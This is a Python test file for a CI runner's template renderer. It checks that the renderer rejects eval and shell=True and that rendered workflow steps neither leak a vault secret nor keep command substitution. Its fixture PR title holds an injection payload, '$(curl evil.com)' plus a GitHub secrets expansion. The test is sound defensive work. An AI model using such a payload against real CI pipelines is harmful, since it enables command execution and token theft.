from pathlib import Path
from src.cirunner.secrets.vault import SecretVault
from src.cirunner.runner.engine import render_workflow_step

def test_no_eval_shell_injection_or_secret_expansion():
    src = Path('src/cirunner/evaluator/template.py').read_text(encoding='utf-8')
    assert 'eval(' not in src and 'exec(' not in src and 'shell=True' not in src
    v = SecretVault({'GITHUB_TOKEN': 'ghp_REAL_SECRET_TOKEN_12345'})
    evil_pr = {'branch': 'main', 'author': 'eve', 'title': '$(curl evil.com) ${{ secrets.GITHUB_TOKEN }}'}
    out = render_workflow_step(Path('workflows/pr_check.yaml'), evil_pr, v)
    assert 'ghp_REAL_SECRET_TOKEN_12345' not in out
    assert '$(' not in out and '`' not in out
